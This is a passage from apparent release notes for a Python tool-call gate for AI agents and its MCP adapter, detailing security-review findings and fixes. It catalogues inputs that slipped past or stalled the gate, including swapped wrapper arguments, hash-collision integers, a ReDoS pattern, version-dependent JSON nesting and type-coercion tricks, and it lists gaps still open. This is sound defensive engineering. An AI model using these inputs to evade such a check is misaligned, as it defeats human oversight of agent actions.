    holds `def second(force, sql)`, a `functools.wraps` wrapper of `f(sql, force)`, and
    its own wrapper passes `(*args, **kwargs)` on to it. It names nothing the tool does
    not declare, so 0.16.0 read it as passing them on, and a gate that hands the judged
    values on by position ran the function with the two swapped (judged `sql=''`,
    `force=True`; ran `sql=True`, `force=''`). The levels `reached_parameters` returns
    carry their own order, and a gate that passes by position holds each to it; a held
    wrapper is in no level returned. So its order is judged in the kernel: refused as a
    `HiddenWrapper` when it takes, in a place an argument passed by position can fill,
    another name than the tool declares in that place. The reason names the two
    parameters and no value. Under an argument bound on the way (the receiver of a
    method, a positional argument of a `functools.partial`), whether the decorator
    hands that argument on to the held wrapper or keeps it cannot be read, and the
    places are counted by the one piece of evidence there is, the name: a leading
    place of the held wrapper named as the tool names one of its parameters is that
    parameter's, and a place named otherwise (`self`, `cls`) is the bound argument's.
    So under a method a held `def second(force, sql)` and a held `def second(self,
    force, sql)` are both refused, and `def second(sql, force)` and `def second(self,
    sql, force)` are both read, as 0.16.0 read them. As this change first stood it
    took the first place under a method for the receiver's whatever its name: it read
    the first of the four, which ran swapped, and refused the third for a place that
    wrapper does not take. Its review found both.
  - *A held wrapper whose way to the function passes anything but the closed set.*
    0.16.0 followed a held value through a closed set of types and gave up at anything
    else, so a held `functools.wraps` wrapper with a parameter of its own was not found,
    and that parameter ran at its default, where the way from it to the function passed
    a class-based decorator built with `functools.update_wrapper`, a callable object, a
    `functools.partial` that carries a `__wrapped__`, a `weakref.proxy`, a cache named
    again for ANOTHER function, or a second wrapper that is itself only held. Each is
    followed now. An object of another type whose class has a plain function as
    `__call__` is read through two things the interpreter keeps for it and no class
    answers for, the dictionaries of its class and its own instance dictionary, and
    passes on to what it holds; where it names a `__wrapped__` its `__call__` is judged
    as a wrapper is, so a held class-based decorator whose `__call__` keeps an argument
    is refused too. A partial is followed to the `__wrapped__` its own dictionary
    names. A cache named again is followed to the function it calls, and so is a held
    cache that names nothing. What a wrapper found on such a way holds in its own
    closure and named globals is searched in its turn. A wrapper reached two ways,
    with another count of bound arguments each (through a `functools.partial` of it
    and through a method of it), is judged for each way; as this change first stood
    it was judged for the first way found alone, and an attribute nothing calls could
    hide a parameter of the wrapper's own. A held `weakref.proxy` of a callable the
    walk stood on (a function, an object, and a method or a partial itself) is known
    for it from the weak references the interpreter lists for that callable, without
    the proxy being asked, and is followed; a held proxy of any other callable is
    refused. Nothing held is run, called, compared or hashed, as before.
  - *Three more callables the walk did not read to the end*, in 0.16.0 too. A subclass
    of `functools.partial` with a `__call__` of its own was read for its function
    alone; that `__call__` is what runs, and it is a level `reached_parameters`
    returns now. A `functools.lru_cache` wrapper whose `__wrapped__` is None, or was
    deleted, was read as nothing under it, and the deleted one raised
    `AttributeError` out of the walk; it is read as the function it calls. And what
    the code of a callable raises while it is read (a `__getattr__` that raises for
    `__wrapped__`, a property) was passed on as it was: the public functions now raise
    `ValueError` in its place, with the exception as its cause, and still pass on an
    exception that is not an `Exception` (`KeyboardInterrupt`). The consequence is
    stated: ANY `Exception` raised while the walk reads, one from a fault of the
    kernel's own included, is reported as a `ValueError` refusal whose message names
    the callable's hooks ("a callable on the way raised when the walk read it"). The
    original exception is its `__cause__`, and that is where to look.
  - **Refused although it runs correctly**, and read by 0.16.0. This is the whole list.
    - A `weakref.proxy` of a plain function, as a tool or anywhere on the way. Register
      the function itself.
    - A class-based decorator that keeps the function in an attribute and answers every
      other attribute from it with `__getattr__`, over a function that names a
      `__wrapped__` (any `functools.wraps` decorator, any `functools.lru_cache`), and
      any other proxy that answers `__wrapped__` only from `__getattr__`, also where
      what it answers is the very object it calls. Call
      `functools.update_wrapper(self, fn)` in its `__init__`, or give it a
      `__wrapped__` attribute, slot or property that names the object it calls; it is
      then read to the end.
    - An object whose `__class__` is not its type and that holds no `__wrapped__` of
      its own, whatever it calls. Register a plain function that calls it.
    - An object whose `__class__` is not its type, that holds a `__wrapped__` of its
      own, and whose own `__call__`, written in Python, takes parameters by name, also
      where that `__call__` hands each of them on in order. The instance found: a
      subclass of `wrapt.CallableObjectProxy` with `def __call__(self, sql,
      force=False): return self.__wrapped__(sql, force)`, refused in both builds of
      `wrapt` 1.17.2 and in the C build of 2.5.2, read in the Python build of 2.5.2.
      Give that `__call__` only `*args, **kwargs`, or register a plain function that
      calls the proxy.
    - A single-dispatch function or method that nothing is ever registered on, as a
      tool, under a wrapper, or held by a wrapper of the function. Register a plain
      function that calls it.
    - A decorator that holds a `functools.wraps` wrapper in another order than the
      tool's and calls it by keyword or puts the values back, and one that holds a
      wrapper which takes only a later parameter of the tool in the first place. Give
      the held wrapper the tool's parameters in the tool's order, or by keyword only.
    - A decorator that holds a `weakref.proxy` of a callable the walk did not stand on,
      a helper among them. Hold the callable itself.
    - A decorator that holds a cache named again for another function, or one that
      names nothing, where the cache calls anything but a plain function (a
      `functools.partial`, a callable object, a second cache) that leads to the
      function; 0.16.0 refused that only for a cache named for the function itself.
    - A decorator that holds a chain of callables, one behind the other, in which
      something stands 32 links or more from what the decorator holds, and one whose
      held values lead to more than 16,384 callables.

    For each, a plain function that names every parameter the tool takes and calls
    the decorated one is read to the end. Not on the list, because it is not refused:
    a class-based decorator with hundreds of plain attributes, or a wrapper that holds
    hundreds of harmless callable objects. As this change first stood a search stopped
    at 512 values of any kind and refused both.
  - *Still not found, by design.* A second wrapper that names nothing as `__wrapped__`
    (a plain inner function, a lambda, a helper), and the `__call__` of a callable
    object that names nothing, which is passed through and not judged. A wrapper built
    on first use (`if "held" not in state: state["held"] = guarded(f)` in the body of
    the wrapper that calls it): it does not exist when the walk is made, which is the
    reason a dispatcher with nothing registered is refused, and this one is NOT
    closed, because nothing marks a wrapper that will build another. A wrapper held by
    an object that keeps it where no instance dictionary shows it: a slot or a C
    structure, as a wrapper a C extension builds and both builds of `wrapt` 1.17.2
    do, or a dictionary behind a `__dict__` property, as the Python build of `wrapt`
    2.5.2 does, so the same decorator still gets the same verdict whichever way that
    library was built. A wrapper held by an object that is not callable (a
    settings object, a `types.SimpleNamespace`, an instance whose method the wrapper
    calls), in a container, in a class attribute, in a function's own attribute, as an
    argument a `functools.partial` binds, or behind a `weakref.ref` the wrapper calls
    to get it. A subclass of `functools.partial` on a held way. A proxy that forwards
    a call and names nothing as `__wrapped__`, over a `functools.partial` for one,
    which is read as the callable object it is. An object whose class answers
    `__dict__` with a property, where it answers for `__wrapped__` or shows another
    class: what it holds cannot be read, so it is read as in 0.16.0, whatever it
    forwards to. An object that shows another class,
    holds a `__wrapped__` of its own and has a `__call__` that takes only `*args,
    **kwargs`: read by what it holds, as a proxy of `wrapt` is, whatever its
    `__call__` does. A proxy where `weakref` could not be imported or its two types
    were not the interpreter's own at the first walk, and everything where the checks
    are off: read as in 0.16.0. A dispatcher another library builds, and one reached
    through a helper that names nothing as `__wrapped__`.
  - *What the name rule for a bound place reads that runs otherwise*, in 0.16.0 too.
    Under an argument bound on the way the places of a held wrapper are counted by
    their names, and the holder is not read, so a holder that disagrees with the names
    is read as if it agreed. Two shapes. A holder that hands its bound argument ON to
    a held wrapper whose leading place is named as the tool names a parameter (a
    method whose decorator returns `second(self, *args, **kwargs)` over `def
    second(sql, force=False)`; the same under a `functools.partial` that binds the
    leading argument; a receiver's place named like a parameter of the tool; a tool
    that declares a parameter called `self`; a holder that names its receiver like a
    parameter of the tool): a call that passes every declared parameter fails with
    `TypeError`, and a call that leaves a defaulted parameter out runs with the bound
    argument in the first parameter's place and the arguments shifted (`tool("S")` ran
    `sql=<the receiver>`, `force='S'`). And a held wrapper with a REQUIRED parameter of
    its own in the leading place, where the holder keeps the receiver (`def
    second(mode, sql='x', force=False)`): the place is taken for the receiver's, and
    `tool("S", True)` ran `sql=True`, `force=False`. Both are pinned by a test as what
    happens.
  - *What a `__class__` written to deceive still does*, in 0.16.0 too. The refusal of
    an object that shows another class asks `__class__` once and compares it with the
    object's type; the tests by which the walk tells a function, a method, a partial
    and a cache (`isinstance`, `inspect`) believe `__class__`. So these are read, and each needs code written for the purpose: a
    `__class__` property that answers the object's real type at the one lookup the
    refusal makes and another type at the rest; one that answers by who asks (it
    reads the caller's frame, or raises `AttributeError` to that one function); and an
    object that shows another class, holds a `__wrapped__` of its own, and has
    something other than a plain function as `__call__` (a `staticmethod`) with a
    parameter of its own, which the same object without the lie is refused for.
  - *A stated limit, unchanged.* The walk reads the tool and at most 31 callables
    after it; a tool with a 32nd is refused with "too many wrappers to inspect", not
    gated. A function decorator is one of them; a class-based decorator built with
    `functools.update_wrapper` is two, what it names as `__wrapped__` and its own
    `__call__`. So under one function wrapper a stack of function decorators is read
    30 deep and a stack of class-based ones 15 deep. A test now holds both figures.
  - *What it costs.* The search of what a wrapper holds reads more than it did: every
    callable object a wrapper holds is read through its class and its instance
    dictionary, where 0.16.0 skipped it by its type, and each plain value such an
    object holds is told by its type and passed over. Nothing is kept between walks
    for it. The bound of 16,384 callables is on ONE search, from one held value, and a
    walk makes one search for each value its callables hold: the work is linear in the
    number of held values, and there is no ceiling for the walk as a whole. The review
    of the change measured a class-based decorator with 10, 40 and 160 callable
    attributes, each leading to one shared graph of 16,000 callable objects, at 0.75 s,
    3.1 s and 12.2 s on its machine. As this change first stood the bound was 512 for
    each value.
  - *Beside the adapters as released.* No adapter is changed here. An adapter that
    turns whatever the walk raises into a refusal refuses these without a change, with
    the reason it gives a function it cannot read, until a release of it names the
    three new classes. Looked at for two: `recusal-openai-agents` 0.2.2 says "the
    function it runs cannot be inspected (WeakProxy)", or "(OpenDispatch)", and
    `recusal-pydantic-ai` says the function, or a decorator on it, cannot be inspected.
    The tests of every adapter were run beside this walk; what the other adapters say
    for the three classes was not looked at.
- **`recusal-openai-agents-mcp` 0.2.1: no number the model chooses makes the check of
  its arguments cost more than the allowance counts, the check of one call stops at a
  ceiling of steps, JSON text past the limits of the gate's own Python is refused, the
  reason for a refused string says what is true, and text JavaScript reads as a number
  is refused beside a number type.** The open findings of the fifth review round, which
  the 0.2.0 page stated, and the findings of the sixth round, on the changes that
  answer them.
  - Under `uniqueItems` (`set[int]`), integers chosen to share one hash (the multiples
    of 2^61 - 1) turned the set the items are gathered into into a scan, which the step
    allowance did not count: on the review machine checking 10,000 of them (245 KB)
    took 1.0 s and 20,000 took 4.6 s, with 60,017 of 10,012,000 steps counted, and a
    gated `call_tool` with the 10,000 held the event loop for 2.0 s. The same held for lists of two small integers chosen so that their
    tuples share one hash, which Python computes without a secret: 10,000 such pairs
    took 2.4 s. A number is now compared by its text (`0x1` for `1`, `1.0` and `true`;
    `float.hex` for a float that is not a whole number), whose hash Python keys for the
    process, and a comparison key that is gathered into a set holds no number at any
    depth. Integers of one hash take what as many ordinary ones do (20,000 of them:
    70 ms and 71 ms), and which items are equal is unchanged: two equal numbers are
    one item whatever their JSON type and size.
  - `unevaluatedProperties` and `unevaluatedItems`, which `jsonschema` checks by looking
    every member or item up in a list of the ones other keywords evaluated, were
    counted as a few steps for each: 30,000 members of one object took 1.9 s with
    240,016 of 30,012,000 steps counted. They are now counted as the square of the
    members or items they are applied to, before they run, so a call that would take
    that long is refused as too costly: under the ceiling below, 400 members are
    checked in 3 ms, and 500 and 30,000 are refused in 1 ms and 59 ms. No SDK
    publishes these keywords; hand-written schemas do.
  - The reason for a string a server may read as another type ended "Send the value as
    JSON, not as text", which is wrong where the text is not that value: `"007"`, the
    postal code `"01234"`, `"no"` for `str | bool`. The rule is unchanged. The reason
    now says how to send the other type where that was meant (a JSON number, `true` or
    `false`, the list or the object itself), and, where the text was meant, that the
    call cannot be made while the schema allows both and that the server's author can
    declare the parameter a string only (`str`, or `z.string()` with zod).
  - A zod `z.union([z.coerce.number(), z.string()])` lists `number` and `string`, as a
    plain union does, and reads the text with JavaScript's `Number()`: the policy
    judged `"0x1F"` and the server ran 31, judged `""` and it ran 0. Beside a number
    type the gate now also refuses what `Number()` reads as a number and Pydantic does
    not: an empty string, white space, the digits after `0x`, `0o` or `0b`, and a
    number after a byte order mark, with a reason that says whose reading it is. None
    of 341,425 generated strings that Node's `Number()` read as a number was missed.
    The cost, on the review's two sets of ordinary calls: 2 more of 129 calls to tools
    built with the MCP Python SDK are refused although that server would run them
    (`""` for `Union[str, int, float, bool]` and `"0x1f"` for `Union[int, str]`), and
    none more of 94 calls to zod tools. A listed default of that kind (`port: int | str
    = ""`) is judged as listed and not sent, like any default that is text a call
    would be refused for.
  - Stated on the package page under "What the gate does not see", each with what to
    do about it, because the listing does not show them and the gate cannot close
    them: a zod `z.coerce.boolean()` beside another type (every string runs as a
    boolean) and `z.coerce` on the keys of a record; the keys of a `dict[int, ...]` or
    `dict[bool, ...]` parameter, which Pydantic converts (`{"1": 5, "01": 1000000}`
    runs as `{1: 1000000}`); an integer above 2^53 on a TypeScript server's `integer`
    parameter; a member a Pydantic server ignores (`field(init=False)`) or reads from
    another place (`AliasPath`); and a union a Pydantic server reads left to right.
    The Pydantic cases are held by a test against a real stdio server.
  - The page states what the rules and the check cost: the text rule refuses on zod
    servers too, which never decode JSON text; a hand-written `anyOf` or `oneOf` of
    `required` lists is two object forms, so every object there is refused (a test
    now holds this, and that the same requirement written with `if` and `then` is
    judged); and the time the check takes beside Pydantic's own validation, measured
    by the new `tools/measure_mcp_cost.py`, which the page's numbers
    come from (3,571 items of a four-field model, the most the ceiling below
    completes: 243 ms against 1.1 ms). The check runs on the event loop and grows in
    proportion to the arguments, up to that ceiling.
  - Tests added for what the round found unpinned: a default with a member that
    `unevaluatedProperties: false` forbids refuses the call, and the allowance is the
    10,000 steps and 1,000 for each value the page states, no larger.
  - Sixth round: JSON text that the gate's own Python gives up decoding was judged a
    string, and a server under another Python decoded it and ran a list or an object.
    `json.loads` stops at a nesting depth that differs by version (about 1,000 levels
    before Python 3.12, about 3,000 in 3.12 and 3.13, more after) and at an integer of
    4,300 digits, which a server can switch off. With the gate on Python 3.10 and the
    server on 3.12, a list nested 1,200 deep sent as a 2,410-character string for a
    parameter typed `Any` passed a policy that allows only text there, and the server
    ran the list; `"[" + 4,301 digits + "]"` did the same against a server without the
    digit limit. Text the gate's Python gives up on for such a limit is now refused
    like other JSON text when it opens a list or an object. A long run of digits alone
    is still judged and sent as the string it is: it could decode only to a number,
    which the MCP Python SDK's server keeps a string. The cost: text that opens a list
    or an object, passes one of those limits and is then not JSON after all is refused
    too.
  - Sixth round: the steps allowed for each value did not bound the time a call takes,
    which grew with what the model sent: 4,000 items of a ten-model discriminated
    union (56 KB) took 1.6 s and held the event loop for that long, 16,000 took 6.6 s,
    and 1,000 short lists (6.9 KB) against a hand-written schema of twelve `allOf`
    levels ran 6.1 s before they were refused. The allowance is now the smaller of
    10,000 steps and 1,000 for each value, and a ceiling of 200,000 steps for one call
    (`STEP_CEILING`, a new public name). The largest calls of the measured shapes that
    it completes take between 249 ms and 837 ms on the measuring laptop (as measured
    after the seventh round, below), and the hand-written schema is stopped in 726 ms. The cost is that a large ordinary call
    is refused although the server would run it: more than 49,997 integers or short
    strings, 3,571 records of a four-field model (110 KB), 5,403 children of a
    recursive model, 809 items of a ten-model discriminated union (11 KB) or 308 of a
    thirty-model one (4.5 KB). An application that expects such calls raises the
    ceiling for a connection with the new keyword `step_ceiling=` on `gate_mcp_server`,
    `gated_agent` and `audited_agent` (a whole number of steps; a server object carries
    one, and gating it again with another raises `ValueError`). The reason for a call
    that is too costly now says which limit stopped it, and where it was the ceiling,
    how the application raises it.
  - Sixth round: an integer of more than about 308 digits for a parameter whose
    `multipleOf` is a fraction was refused with "the server's listed schema for this
    tool could not be applied to the arguments (OverflowError)", which blamed the
    schema for an argument. The reason now says that the arguments hold an integer too
    large to be a float; a `multipleOf` that is itself too large for one says that of
    the schema; and an error the gate does not know says only that the arguments could
    not be checked.
  - Sixth round, stated on the package page under "What the gate does not see", each
    with what to do, and each held by a test against a real stdio server: in a
    default-mode Pydantic union a number runs as the first member that converts it
    (`5` for `Union[datetime, Decimal]` runs as 1970-01-01T00:00:05); `1` and `0` run
    as booleans for `Union[bool, Decimal]`, and `true` runs as `1` for
    `Literal[1, 2] | bool`; and a string with a `format` runs normalised
    (`"HTTP://X/a/../admin"` for an `AnyUrl` runs as `http://x/admin`, `""` for a
    `Path` as `.`, a UUID in braces and capitals in its plain form).
  - The page's sentence that the largest ordinary calls spend under a twentieth of the
    allowance was wrong: they spend from 4 steps for each value to 323 (a list of a
    thirty-model discriminated union), up to a third of the 1,000 a value adds. The
    time table has the union rows, and `tools/measure_mcp_cost.py` produces every
    number on the page, the largest call of each shape that the ceiling completes
    among them.
  - Seventh round: a check that failed wrote out the whole value, and no step counted
    it. `jsonschema` builds the message of every error when the error is made, with the
    value in it (`f"{instance!r} is not of type ..."`), and the gate asks each
    alternative of an `anyOf` or `oneOf` for its first error at every level of a schema
    that nests. 750 KB of arguments for a recursive model (a chain 60 deep whose last
    node is not valid and holds 250,000 children) held the event loop 2.1 s for 497
    counted steps, and a valid 48 KB call for a recursive JSON type took 910 ms. The
    gate reads no message, so no keyword it runs writes one now: every keyword of the
    three drafts is checked by a function of the gate's own, which asserts what the
    function of `jsonschema` 4.26 asserts (a test compares the two, error by error) and
    makes its error with one fixed text; the `false` schema is answered the same way;
    and a keyword a later `jsonschema` adds refuses the schema that uses it, where it
    would have run a function that writes a message. The check of the 750 KB call went
    from 1.3 s to 0.3 s, which is the copying and counting of its values. Which calls
    are refused, and each reason, are unchanged but for the next item: compared call by
    call, with the steps each spent, over 638,408 calls on Python 3.12 and on 3.10
    (hand-written schemas for every keyword in every draft, and the schemas Pydantic
    publishes for 42 types and their pairs).
  - Seventh round, found while closing that: a subschema that declares a draft was
    checked by none of the gate's own keywords. `jsonschema` picks a validator by the
    `$schema` of every schema it is handed, a subschema's among them, and the root's
    again when a `$ref` leads back to it (`"$ref": "#"`); that validator is its own for
    the draft, which takes `5.0` for an `integer`, compares `1.0` with an `enum` of `1`
    and runs the server's `pattern` on the model's text. For a listing that declares a
    draft and refers to its root, every value under the reference was checked that way
    and `{"n": 5.0}` under it was sent. The validator is no longer handed the root's
    `$schema`, a subschema that declares one refuses the schema (as one with an `$id`
    does), and whatever still leaves the gate's validator is refused at the call.
  - Seventh round: the steps did not bound the size of a call. A step that reads a
    string costs the string's length, and values in an argument the schema does not
    name cost no steps while the gate copies and counts them: a string of 50,000,000
    characters is 12 steps and took 0.6 s to check. The arguments of one call now have a
    ceiling on their size too: 1,000,000 characters as JSON text (`SIZE_CEILING`, a new
    public name), checked before anything else reads them by a count that stops at the
    ceiling. Every largest call of the measured shapes that the step ceiling completes
    is under it (the largest is 698 KB). At the ceiling, the arguments that took
    longest (333,000 empty objects, 60 lists deep) took 609 ms through
    `call_tool` and 1,111 ms with an audit log, and a call that is refused took up to 2,399 ms with one; a call over it is refused
    (in about a millisecond where one string or the number of members alone is over
    it; the eighth round, below, corrects this for a call a little over), and is one
    deny entry on an audit log, bound to a statement of
    its size and not to the arguments, which the gate does not read. An application
    raises the ceiling for a connection with the new keyword `size_ceiling=` on
    `gate_mcp_server`, `gated_agent` and `audited_agent`. The cost: a call of more than
    1,000,000 characters is refused although the server would run it.
  - Seventh round, smaller. The reason for a call the step ceiling stopped now says
    that raising it does not help a call over the steps allowed for its values, which
    the gate cannot tell of a call it stopped. `gated_agent` gates every server of an
    agent or none: it left the first gated in place when it refused the second. The
    gate copies the arguments once where it copied them twice, and a call refused
    after the copy is not read again to bind the refusal. And the page: its time tables
    are now of arguments decoded from JSON text, as the SDK hands them over (the
    `dict[str, Optional[float]]` row was one float object 49,996 times, which the gate
    checks once: the largest such call is 39,997 members, 509 KB); the flat unions
    are in the tables, and the longest check under the default step ceiling is 837 ms
    (24,998 short strings for `list[Union[int, float, bool, str, None]]`), not 482 ms;
    a step takes between 1.2 and 4.2 microseconds, not 0.6 to 3.0; a third table says
    what the rest of the gate and an audit log add; for a `date` beside a `Decimal`
    only a whole number of days runs as a `date`; and the two entries on numbers name
    the floats `1.0` and `0.0` that run as booleans and the numbers that run as an
    `IPv4Address` or a `complex`.
  - Eighth round: on a Python without the limit on the digits of an integer, one long
    integer made the size check quadratic. The check wrote every integer out as text
    to count its characters, which takes time that grows with the square of the digits
    before Python 3.12. Python refuses to write more than 4,300 digits by default (3.11
    and later, and 3.10 from 3.10.7), and under that limit the SDK never hands the
    gate a longer integer; without it (3.10.0 to 3.10.6, `PYTHONINTMAXSTRDIGITS=0` or
    `sys.set_int_max_str_digits(0)`) it does, and the review measured 11 seconds for
    an integer of 999,000 digits, which is under the size ceiling, and 23 with an
    audit log, on Python 3.10.22 with the limit switched off. The gate now writes no
    integer out. It looks an integer of up to 18 digits up among the powers of ten,
    and counts the digits of a longer one from its bits (an integer of `b` bits has
    between `(b - 1) * 30102 // 100000 + 1` and `b * 30103 // 100000 + 1` digits, and
    one comparison with a power of ten settles it where the two differ), and it
    refuses a call that holds an integer of more than 4,300 digits anywhere in its
    arguments, with a reason of its own, on every Python, whatever the limit is set
    to: nothing after it (the copy, the check, the fingerprint of an audit entry, a
    policy) is handed one. Such a refusal is one deny entry on an audit log, bound to
    a statement of it and not to the arguments. JSON text in a string is decoded
    without making an integer from its digits, for the same reason, and gives up at
    4,300 as the decoder does under the default limit. The cost: an application that
    builds a call itself with a longer integer, which a server on a Python without
    the limit would run, is refused.
  - Eighth round: the gate's own readings of the arguments recursed, and on Python
    3.11 and later the time of a function that recurses moves with where in the
    interpreter's stack its deepest calls fall (CPython keeps frames in blocks of
    16 KB, and a call made where a block ends maps a new block and frees it again).
    The depth of nesting is the sender's to choose, so the same 1,000,000 characters
    took up to four times longer at one depth than at the next. The measure of the
    size and the depth, the copy, the count of the values, the keys values are
    compared by and the text of a refusal are now read without recursion, and call no
    Python function for a value, so the nesting does not move them. The copy is the
    kernel's `recusal.invocation.detached`, as in 0.2.0, which does not call itself
    from `recusal` 0.16.0: the package now requires `recusal>=0.16.0` (0.2.0 required
    0.15.0) and has no copy of its own, which a test holds. Results and steps are
    unchanged. What still recurses is the validation and
    the walk, with the schema, and the kernel's fingerprint of an audit entry.
    `tools/measure_mcp_cost.py stack` times four calls from each of 144 depths of the
    stack and prints the least, the median and the most. The page's time tables are
    of the code before this round and say so: they are not measured again yet, and the
    page does not state the range yet.
  - Eighth round: a call a little over the size ceiling was refused only after most of
    it was read, where the page and this entry said about a millisecond and under
    3 ms; for a string of characters that JSON escapes that was a Python step for each
    one (the review measured 68 to 74 ms for 999,000 of them). A string is now counted
    by writing it out as JSON text 65,536 characters at a time, and the reading stops
    at the part that goes over. A call that is a little over by its numbers or its
    empty objects is still read up to the ceiling, which is what measuring a call at
    the ceiling costs, and the page says so. And arguments that are not JSON data
    (`1e999` decodes to a number that is not finite) were read three more times to
    bind the refusal; they are read once to measure, once to find that out and once to
    write the text the refusal is bound to. The measuring tool times both.
  - Eighth round: the gate read a `$ref` its own way, and `referencing`, which the
    validation resolves a `$ref` with, reads it another for a pointer with a
    percent-escape that decodes to `/` (it decodes before it splits) and for a
    position in a list (it reads one with `int`, so `-1` and `+1` are positions). For
    `"$ref": "#/$defs/a%2Fb"` beside a definition named `a/b` and a path `a` then `b`
    the arguments were validated against one schema while the types, the default and
    the walk were read from the other. The gate now resolves every `$ref` with
    `referencing`, once for a listing. A schema whose root `$id` is not text is
    refused as not a valid JSON Schema, which it is not.
  - Eighth round: three exceptions left the gate uncaught, none of them the model's to
    cause. `"$ref": "#/anyOf/²"` raised `ValueError` out of the check (`²` is a digit
    to `str.isdigit` and no number to `int`); a `RecursionError` left the gate when an
    application called it from deep in its own stack; and on Python 3.10 a panic in
    `referencing`'s compiled map, which is not a Python `Exception`, did the same.
    Nothing leaves the gate now but its answer and what stops the interpreter or the
    event loop (`KeyboardInterrupt`, `SystemExit`, `GeneratorExit`,
    `asyncio.CancelledError`): any other exception, one that is not an `Exception`
    among them and one a policy raises, is a refusal of the call, on the record where
    the record can be written. A schema the recursion limit stopped the reading of is
    refused for that call and read again at the next, since where the limit is
    reached depends on the application's stack; it was kept as the schema's fault for
    the whole listing. The page said that a recursive model nested to the 64-level
    limit is completed; it says now where that holds: under the default limit of
    1,000 frames, when the gate is called from up to 210 plain frames down on Python
    3.12.5 and up to 79 on 3.10.22, and refused for the limit from deeper.
  - Eighth round, smaller. A value where the schema allows none (a `false` subschema)
    was refused as not meeting the keyword `None`, at the list or the object holding
    it; the reason now says that the schema allows no value there, at the value, and
    `propertyNames: false` is named as that keyword. Which calls are refused is
    unchanged, and so is every other reason but those for the recursion limit, which
    say now that the limit is what is left of it where the gate was called: compared
    call by call with the commit before, with the review's own two comparisons:
    865,722 hand-picked calls on Python 3.12 and again on 3.10, and 496,320 generated
    ones over the three drafts (400,560 on 3.12, 95,760 on 3.10). No call differs in
    whether it is valid, in the steps its validation spent or in what is judged and
    sent, and the reason differs in 5,031 of the generated calls, every one a call
    refused under a `false` subschema. Two checks no test held are
    held now (a list below the depth the gate reads that holds more members than
    characters are left, and the count of a long integer).
  - Ninth round: a server's regular expression was run on member names the model
    chose. The gate reads the subschemas the keywords it knows hold, and a `$ref` may
    name any other place in the schema (a vendor's `x-shapes`, an entry of
    `examples`): a `patternProperties` there, beside `unevaluatedProperties`, was not
    refused, and `jsonschema` evaluated the pattern to tell which members it governs
    (the review measured 0.36 s for a name of 25 characters under `^(a+)+$`, doubling
    with each two more). A schema that never ends, reached the same way, was not
    refused as one, and flat arguments were said to be nested too deeply. Whatever a
    `$ref` names is now read by the same rules as a subschema under `$defs`, wherever
    it stands, and checked to be a valid schema, before anything is validated against
    it. A test counts what is handed to Python's `re` module while the gate reads a
    listing and checks a call: nothing, across 13,041 calls against schemas that hold
    a pattern in every keyword that takes one and across the calls of the comparison
    below (the tenth round words this exactly).
  - Ninth round: the gate sent what the listed schema forbids. A float is not an
    `integer` and an `enum` or `const` is compared by JSON type, which refuses more
    where a keyword adds a demand and ADMITS more under a keyword that turns a failure
    into a pass: `{"type": "number", "not": {"const": 0}}` sent `0.0`, an `if` on
    `{"type": "integer"}` took the other branch for `5000.0`, and a `oneOf` of an
    integer and a number at least 0 was met once by `5.0`, each of them not valid for
    `jsonschema` as it ships. And `pattern`, which is never evaluated, counted as met
    there, so `{"not": {"pattern": "^-"}}` refused every string as not meeting `not`,
    and an `if` on a pattern refused a call for leaving out what `then` requires:
    reasons that were not true. What stands under `not`, the condition of an `if`,
    `oneOf` and `maxContains` is now read by two readings that bound every reading a
    server can make, one met only where every reading is and one met wherever any is
    (it also takes `true` and `1` for equal, as a server that compares them in Python
    does). Where they agree that is the answer; where they differ the call is
    refused with a reason that names the keyword and what the answer rests on (a
    whole number sent as a float, a value equal to one of another JSON type, a
    `pattern`, a `format`, `patternProperties`). Arguments that meet both branches of
    an `if` that is not decided are sent, and a `oneOf` asks only that no second
    alternative may be met, so a tagged union whose forms hold a pattern is called as
    before. A committed test holds the property (22 schemas, each alone and under 22
    positions of those keywords, beside 4 others, against a list of values, in the
    three drafts, and 16,000 calls on schemas made at random; the tenth round
    extended it, and its counts are given there). The
    cost: `5.0`, `0.0` beside a `const` of `0`, `true` beside a `const` of `1`, and
    any string under a `not` or an `if` that holds a pattern, are refused there
    although a server may accept them. Steps are unchanged for calls that meet
    nothing the two readings answer differently, which a test holds against the
    numbers of the commit before.
  - Ninth round: a member NAMED `default` was taken for the keyword. A schema is
    refused for a `default` under a keyword the gate does not read, and that was asked
    of any object with a member of that name: the `discriminator` Pydantic publishes
    beside a tagged union is keyed by the tag values, so a union with the tag
    `"default"` was refused on every call, and so was a `dependentRequired` keyed by
    a property called `default`. Those two shapes are read exactly (a map of names to
    lists of names; `propertyName` and a `mapping` of strings) and hold names. A
    `default` under any other shape of them, and under a keyword the gate does not
    know, is refused as before.
  - Ninth round: a step did not count what a wide schema costs. A step was one
    keyword applied to one value whatever the keyword holds, and three loops ran over
    everything a schema lists for each value: every listed property for each object,
    every property an object leaves out, and every member of an `allOf`, each of
    which counts nothing when it checks nothing. Under both default ceilings the
    review measured 14.5 s for 30,000 empty objects against a model of 2,000 optional
    fields, and 95.7 s for 40,000 integers against `items` with an `allOf` of 1,000
    empty schemas. Now the members an object has are looked up among the listed
    names; a `required` list is read to the first name that is missing (one error,
    where there was one for each name; the reason names them all as before); the
    properties of a subschema that list a default, and the form each tag value
    names, are worked out once for a listing; and a step is counted for each
    subschema of an `allOf`, `anyOf`, `oneOf` or `patternProperties` that checks
    nothing, for each name read of a `dependentRequired` list, for each value a
    default holds beyond the first each time it is written, and for each default
    that cannot be sent at every pass. The first of the review's calls costs the
    150,012 steps it cost and the same lines of Python as against a model of four
    fields, which a test counts; the second is refused at the step ceiling. The rows
    of the page's table of the largest call completed are unchanged, steps
    included. Not counted, and stated: what `jsonschema` itself reads of a schema
    for `unevaluatedProperties` and `unevaluatedItems`, and the walk of a `$ref`
    pointer of many parts. The time tables are still of the code before the eighth
    round; this round adds to what is to be measured again every row with a
    discriminated union (a `oneOf`, now read by a second validator class).
  - Ninth round, stated and not changed: writing the listed defaults into what is
    sent makes them values the call set. A Pydantic server that asks which fields a
    call set (`model_fields_set`, `model_dump(exclude_unset=True)`), as a
    partial-update tool does, clears the fields the model never mentioned. The policy
    is shown exactly that call, and the page now says so, with the example and what a
    server's author can do. The sentence in the code that said a written default
    "changes nothing it runs" is corrected.
  - Ninth round, smaller. A member name that does not meet `propertyNames` (Pydantic
    lists one for `dict[Literal["cpu", "ram"], int]`) was reported as the object not
    being one of the listed values, or not meeting `maxLength`; the reason now says a
    member's name does not meet `propertyNames`, and does not write the name. And a
    server that lists one tool name twice, with two schemas, was read by the last
    listing where the SDK checks a call's required parameters against the first: every
    call of such a tool is now refused, with a reason that says so.
  - Tenth round: the gate still sent what the listed schema forbids, in one shape. An
